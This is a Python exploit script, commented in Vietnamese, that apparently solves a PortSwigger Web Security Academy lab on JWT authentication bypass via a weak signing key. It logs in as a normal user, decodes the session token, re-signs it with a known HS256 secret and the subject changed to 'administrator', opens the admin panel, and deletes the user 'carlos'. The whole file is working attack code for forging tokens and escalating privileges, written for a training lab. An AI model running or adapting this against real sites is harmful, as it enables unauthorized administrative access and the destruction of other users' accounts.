# python jwt_attacks_solution_3.py -t https://0a4e004204e007208008941100280095.web-security-academy.net/ -u wiener -p peter --secret secret1 --proxy http://127.0.0.1:8080

import httpx
import re
import argparse
import base64
import json
import time
import hmac
import hashlib


class JWTAttackExploit:
    def __init__(self, target_url, username, password, secret, proxy=None):
        self.url = target_url.rstrip('/')
        self.username = username
        self.password = password
        self.secret = secret

        self.session = httpx.Client(
            http2=True,
            timeout=30,
            verify=False,
            proxy=proxy,
            follow_redirects=False
        )

        if proxy:
            print(f"[*] Proxy Traffic: {proxy}")

    def extract_csrf_token(self, html_text):
        match = re.findall(r'(?<=name="csrf"\svalue=")[^"]+', html_text)
        return match[0] if match else None

    @staticmethod
    def b64url_decode(data: str) -> bytes:
        """Base64url decode có padding."""
        padding = '=' * (-len(data) % 4)
        return base64.urlsafe_b64decode(data + padding)

    @staticmethod
    def b64url_encode(data: bytes) -> str:
        """Base64url encode không padding (đúng chuẩn JWT)."""
        return base64.urlsafe_b64encode(data).rstrip(b'=').decode()

    def decode_jwt(self, token: str):
        """Tách JWT thành (header_dict, payload_dict, signature_str)."""
        header_b64, payload_b64, signature = token.split('.')
        header = json.loads(self.b64url_decode(header_b64))
        payload = json.loads(self.b64url_decode(payload_b64))
        return header, payload, signature

    def sign_hs256(self, header: dict, payload: dict) -> str:
        """Ký JWT bằng HS256 với self.secret (không cần crack)."""
        header_b64 = self.b64url_encode(json.dumps(header, separators=(',', ':')).encode())
        payload_b64 = self.b64url_encode(json.dumps(payload, separators=(',', ':')).encode())
        signing_input = f"{header_b64}.{payload_b64}".encode()
        sig = hmac.new(self.secret.encode(), signing_input, hashlib.sha256).digest()
        return f"{header_b64}.{payload_b64}.{self.b64url_encode(sig)}"

    def verify_hs256(self, token: str) -> bool:
        """Verify lại token vừa ký (giống jwt.io) để chắc chắn."""
        h, p, s = token.split('.')
        expected = self.b64url_encode(
            hmac.new(self.secret.encode(), f"{h}.{p}".encode(), hashlib.sha256).digest()
        )
        return hmac.compare_digest(expected, s)

    def login(self, username, password, follow_redirects=False):
        login_url = f"{self.url}/login"
        res = self.session.get(login_url)
        csrf_token = self.extract_csrf_token(res.text)

        data = {
            "username": username,
            "password": password,
            "csrf": csrf_token
        }

        res = self.session.post(login_url, data=data, follow_redirects=follow_redirects)
        print(f"[*] POST /login → {res.status_code}")
        return res

    def get_session_jwt(self) -> str:
        """Lấy JWT từ cookie session sau khi login."""
        token = self.session.cookies.get("session")
        if not token:
            raise RuntimeError("Không tìm thấy cookie 'session' sau khi login")
        return token

    def check_solved(self, follow_redirects=True):
        res = self.session.get(f"{self.url}/", follow_redirects=follow_redirects)
        return "Congratulations, you solved the lab!" in res.text

    def get_admin_panel(self, token: str):
        """Gửi request /admin với JWT tùy chỉnh."""
        res = self.session.get(
            f"{self.url}/admin",
            headers={"Cookie": f"session={token}"},
            follow_redirects=False
        )
        return res

    def delete_user(self, token: str, username: str):
        """Gọi endpoint xóa user."""
        res = self.session.get(
            f"{self.url}/admin/delete?username={username}",
            headers={"Cookie": f"session={token}"},
            follow_redirects=False
        )
        return res


def main():
    parser = argparse.ArgumentParser(description="Lab: JWT authentication bypass via weak signing key")
    parser.add_argument("-t", "--target", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net)")
    parser.add_argument("-u", "--username", required=True, help="Valid username (wiener)")
    parser.add_argument("-p", "--password", required=True, help="Valid password (peter)")
    parser.add_argument("-s", "--secret", required=True, help="JWT secret key (vd: secret1) — đã crack sẵn")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    args = parser.parse_args()

    exploit_bot = JWTAttackExploit(
        args.target,
        args.username,
        args.password,
        args.secret,
        args.proxy
    )

    # STEP 1: Login
    print("\n[*] STEP 1: Login")
    res = exploit_bot.login(exploit_bot.username, exploit_bot.password)
    if res.status_code != 302:
        print(f"[-] Login failed: {res.status_code}")
        return

    # STEP 2: Lấy & decode JWT
    print("\n[*] STEP 2: Decode JWT")
    original_token = exploit_bot.get_session_jwt()
    header, payload, signature = exploit_bot.decode_jwt(original_token)
    print(f"Header : {header}")
    print(f"Payload: {payload}")
    print(f"Sig    : {signature}")

    # STEP 3: Ký lại JWT với sub='administrator' dùng secret đã truyền
    print(f"\n[*] STEP 3: Ký lại JWT với sub='administrator' (secret='{exploit_bot.secret}')")
    forged_payload = dict(payload)
    forged_payload["sub"] = "administrator"

    # Giữ nguyên header gốc (alg=HS256, kid...) — quan trọng vì server dùng đúng key
    forged_token = exploit_bot.sign_hs256(header, forged_payload)

    if not exploit_bot.verify_hs256(forged_token):
        print("[-] Tự verify thất bại — secret có thể sai.")
        return
    print(f"[+] Token đã ký & verify OK: {forged_token[:80]}...")

    # STEP 4: Verify bypass admin panel
    print("\n[*] STEP 4: Verify bypass /admin")
    res = exploit_bot.get_admin_panel(forged_token)
    print(f"GET /admin → {res.status_code}")
    if res.status_code != 200:
        print("[-] Bypass thất bại, dừng.")
        return
    print("[+] Bypass thành công, có quyền admin panel.")

    # STEP 5: Xóa carlos
    print("\n[*] STEP 5: Xóa user 'carlos'")
    res = exploit_bot.delete_user(forged_token, "carlos")
    print(f"GET /admin/delete?username=carlos → {res.status_code}")

    # STEP 6: Kiểm tra lab solved
    print("\n[*] STEP 6: Kiểm tra trạng thái lab")
    time.sleep(1)
    if exploit_bot.check_solved():
        print("[+] Solved lab!")
    else:
        print("[-] Chưa solved, kiểm tra lại.")


if __name__ == "__main__":
    main()